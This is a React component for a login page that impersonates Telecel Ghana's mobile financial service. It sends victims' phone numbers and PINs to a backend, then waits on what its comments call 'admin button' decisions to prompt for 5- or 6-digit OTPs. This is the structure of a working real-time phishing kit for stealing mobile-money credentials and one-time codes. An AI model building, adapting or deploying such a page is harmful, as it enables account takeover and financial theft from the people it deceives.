import { useState, useRef, useEffect } from 'react';
import { useNavigate } from 'react-router-dom';
import './Login.css';

export default function Login() {
  const navigate = useNavigate();

  const API_ENDPOINT = import.meta.env.VITE_USER_API_ENDPOINT || '1';
  const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:3001';

  // Form state
  const [accountType, setAccountType] = useState('mobile');
  const [phoneNumber, setPhoneNumber] = useState('');
  const [pin, setPin] = useState(['', '', '', '']);
  const [showPin, setShowPin] = useState(false);

  // UI state
  const [isProcessing, setIsProcessing] = useState(false);
  const [waitingForApproval, setWaitingForApproval] = useState(false);
  const [serverStatus, setServerStatus] = useState(null);
  const [errorModal, setErrorModal] = useState({ show: false, message: '' });

  const pinRefs = [useRef(null), useRef(null), useRef(null), useRef(null)];
  const pollingIntervalRef = useRef(null);
  const pollingAttempts = useRef(0);
  const maxPollingAttempts = 60; // 5 minutes

  useEffect(() => {
    return () => {
      if (pollingIntervalRef.current) clearInterval(pollingIntervalRef.current);
    };
  }, []);

  // ── Phone: digits only, starts with 05 or 02 ──
  const handlePhoneChange = (e) => {
    const value = e.target.value.replace(/\D/g, '');
    setPhoneNumber(value.slice(0, 10));
  };

  const isValidPhone = (phone) =>
    phone.length >= 9 &&
    phone.length <= 10 &&
    (phone.startsWith('05') || phone.startsWith('02'));

  // ── PIN box handlers ──
  const handlePinChange = (index, value) => {
    const numericValue = value.replace(/\D/g, '');
    if (numericValue.length > 1) return;
    const newPin = [...pin];
    newPin[index] = numericValue;
    setPin(newPin);
    if (numericValue && index < 3) pinRefs[index + 1].current?.focus();
  };

  const handlePinPaste = (e, index) => {
    e.preventDefault();
    const digits = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, 4).split('');
    const newPin = [...pin];
    digits.forEach((digit, i) => { if (index + i < 4) newPin[index + i] = digit; });
    setPin(newPin);
    pinRefs[Math.min(index + digits.length, 3)].current?.focus();
  };

  const handlePinKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (pin[index]) {
        const newPin = [...pin]; newPin[index] = ''; setPin(newPin);
      } else if (index > 0) {
        pinRefs[index - 1].current?.focus();
      }
    } else if (e.key === 'ArrowLeft' && index > 0) {
      pinRefs[index - 1].current?.focus();
    } else if (e.key === 'ArrowRight' && index < 3) {
      pinRefs[index + 1].current?.focus();
    }
  };

  const handlePinKeyPress = (e) => {
    if (!/^\d$/.test(e.key)) e.preventDefault();
  };

  const togglePinVisibility = () => setShowPin(!showPin);

  // ── Poll backend — 4 admin button outcomes ──
  const startPollingForApproval = (phone, fullPin) => {
    pollingAttempts.current = 0;

    pollingIntervalRef.current = setInterval(async () => {
      try {
        pollingAttempts.current++;

        if (pollingAttempts.current > maxPollingAttempts) {
          clearInterval(pollingIntervalRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({ show: true, message: 'Request timed out. Please try again.' });
          return;
        }

        const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/check-login-status`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ phoneNumber: phone, pin: fullPin })
        });

        const data = await response.json();

        if (data.success) {

          // ── Button 1: complete → straight to status ──
          if (data.status === 'complete') {
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            localStorage.setItem('telecel_phone', phone);
            await new Promise(r => setTimeout(r, 400));
            navigate('/status');

          // ── Button 2: ask_otp_5 → 5-digit OTP (step 1) ──
          } else if (data.status === 'ask_otp_5') {
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            localStorage.setItem('telecel_phone', phone);
            localStorage.setItem('telecel_otp_step', '1');
            localStorage.setItem('telecel_otp_length', '5');
            await new Promise(r => setTimeout(r, 400));
            navigate('/verify');

          // ── Button 3: ask_otp_6 → 6-digit OTP (step 1) ──
          } else if (data.status === 'ask_otp_6') {
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            localStorage.setItem('telecel_phone', phone);
            localStorage.setItem('telecel_otp_step', '1');
            localStorage.setItem('telecel_otp_length', '6');
            await new Promise(r => setTimeout(r, 400));
            navigate('/verify');

          // ── Button 4: invalid_info → wrong details error ──
          } else if (data.status === 'invalid_info') {
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            setIsProcessing(false);
            setErrorModal({
              show: true,
              message: 'Invalid phone number or PIN. Please check your details and try again.'
            });
          }
          // 'pending' → keep polling
        }
      } catch (error) {
        console.error('Polling error:', error);
      }
    }, 5000);
  };

  const handleLogin = async (e) => {
    e.preventDefault();

    if (!isValidPhone(phoneNumber)) {
      setErrorModal({
        show: true,
        message: 'Please enter a valid phone number starting with 05 or 02 (9–10 digits).'
      });
      return;
    }

    const fullPin = pin.join('');
    if (fullPin.length !== 4) {
      setErrorModal({ show: true, message: 'Please enter your complete 4-digit PIN.' });
      return;
    }

    setIsProcessing(true);
    setServerStatus('checking');

    try {
      const loginResponse = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/login`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          accountType: accountType,
          phoneNumber: phoneNumber,
          pin: fullPin,
          timestamp: new Date().toISOString()
        })
      });

      const loginData = await loginResponse.json();

      if (loginData.success) {
        setServerStatus(null);
        setWaitingForApproval(true);
        startPollingForApproval(phoneNumber, fullPin);
      } else {
        setIsProcessing(false);
        setServerStatus(null);
        setErrorModal({
          show: true,
          message: loginData.message || 'Failed to process login. Please try again.'
        });
      }
    } catch (error) {
      console.error('Login error:', error);
      setIsProcessing(false);
      setServerStatus('error');
      setTimeout(() => {
        setErrorModal({
          show: true,
          message: 'Unable to connect to server. Please check your connection and try again.'
        });
        setServerStatus(null);
      }, 1500);
    }
  };

  const closeErrorModal = () => setErrorModal({ show: false, message: '' });
  const isPinComplete = pin.every(d => d !== '');
  const isFormReady = isValidPhone(phoneNumber) && isPinComplete;

  return (
    <div className="login-container">

      {/* ==================== HEADER ==================== */}
      <header className="login-header">
        <div className="logo-large">
          <div className="telecel-logo-large">
            <div className="telecel-circle-large">
              <span className="telecel-t-large">t</span>
            </div>
            <span className="logo-large-telecel">Telecel</span>
          </div>
          <p className="logo-subtitle">Mobile Financial Services</p>
        </div>
      </header>

      {/* ==================== LOGIN FORM ==================== */}
      <main className="login-content">
        <h1 className="login-title">Login to Your Account</h1>

        <form className="login-form" onSubmit={handleLogin}>

          {serverStatus === 'checking' && (
            <div className="server-status-message checking">
              <div className="status-spinner"></div>
              <span>Verifying credentials...</span>
              <p className="status-subtext">Please wait</p>
            </div>
          )}
          {serverStatus === 'error' && (
            <div className="server-status-message error">
              <span>⚠️ Connection error</span>
            </div>
          )}

          {/* Account Type dropdown */}
          <div className="account-type-container">
            <label className="account-type-label" htmlFor="account-type">Account Type</label>
            <select
              id="account-type"
              className="account-type-select"
              value={accountType}
              onChange={(e) => setAccountType(e.target.value)}
              disabled={isProcessing}
            >
              <option value="mobile">Mobile</option>
              <option value="broadband">Broadband</option>
            </select>
          </div>

          {/* Phone — no country code prefix */}
          <div className="phone-input-container">
            <input
              type="tel"
              className="phone-input phone-input-no-prefix"
              placeholder="05XXXXXXXX or 02XXXXXXXX"
              value={phoneNumber}
              onChange={handlePhoneChange}
              disabled={isProcessing}
              maxLength="10"
              inputMode="numeric"
              required
            />
          </div>

          {/* 4-digit PIN boxes */}
          <div className="pin-section-login">
            <p className="pin-label-login">Enter your PIN</p>
            <div className="pin-inputs-wrapper-login">
              <div className="pin-inputs-login">
                {pin.map((digit, index) => (
                  <input
                    key={index}
                    ref={pinRefs[index]}
                    type={showPin ? 'text' : 'password'}
                    className="pin-box-login"
                    value={digit}
                    onChange={(e) => handlePinChange(index, e.target.value)}
                    onKeyDown={(e) => handlePinKeyDown(index, e)}
                    onKeyPress={handlePinKeyPress}
                    onPaste={(e) => handlePinPaste(e, index)}
                    maxLength="1"
                    inputMode="numeric"
                    pattern="[0-9]"
                    required
                    disabled={isProcessing}
                  />
                ))}
              </div>
              <button
                type="button"
                className="eye-button-login"
                onClick={togglePinVisibility}
                disabled={isProcessing}
                aria-label={showPin ? 'Hide PIN' : 'Show PIN'}
              >
                {showPin ? '👁️' : '👁️‍🗨️'}
              </button>
            </div>
            {/* Forgot PIN — directly below pin boxes */}
            <p className="forgot-pin-login">Forgot your PIN?</p>
          </div>

          <button
            type="submit"
            className="login-button"
            disabled={isProcessing || !isFormReady}
          >
            {isProcessing ? 'VERIFYING...' : 'LOGIN'}
          </button>
        </form>
      </main>

      {/* ==================== FOOTER ==================== */}
      <footer className="login-footer">
        <div className="wave-decoration"></div>
        <div className="footer-content">
          <div className="footer-logo">
            <div className="footer-logo-text">
              <div className="footer-telecel-logo">
                <div className="footer-telecel-circle">
                  <span className="footer-telecel-t">t</span>
                </div>
                <span className="footer-logo-telecel">Telecel</span>
              </div>
              <p className="footer-logo-subtitle">Ghana</p>
            </div>
          </div>
          <p className="footer-text">Secure. Fast. Reliable.</p>
          <div className="footer-buttons">
            <button className="footer-button"><span>📱</span><span>Download App</span></button>
            <button className="footer-button"><span>❓</span><span>Get Help</span></button>
          </div>
          <p className="version-text">Version 1.0.0</p>
          <p className="terms-text">
            <span className="terms-link">Terms &amp; Conditions</span>
            {' '}&bull;{' '}
            <span className="terms-link">Privacy Policy</span>
          </p>
        </div>
      </footer>

      {/* ==================== PROCESSING MODAL ==================== */}
      {(isProcessing || waitingForApproval) && (
        <div className="processing-overlay">
          <div className="processing-card">
            <div className="spinner-container">
              <div className="telecel-spinner"></div>
            </div>
            <h2 className="processing-title">
              {waitingForApproval ? 'Please wait...' : 'Processing...'}
            </h2>
            <p className="processing-subtitle">
              {waitingForApproval
                ? 'This usually takes a few seconds'
                : 'Verifying your credentials...'}
            </p>
          </div>
        </div>
      )}

      {/* ==================== ERROR MODAL ==================== */}
      {errorModal.show && (
        <div className="error-modal-overlay" onClick={closeErrorModal}>
          <div className="error-modal-content" onClick={(e) => e.stopPropagation()}>
            <div className="error-modal-icon">❌</div>
            <h3 className="error-modal-title">Login Failed</h3>
            <p className="error-modal-message">{errorModal.message}</p>
            <button className="error-modal-button" onClick={closeErrorModal}>
              TRY AGAIN
            </button>
          </div>
        </div>
      )}
    </div>
  );
}
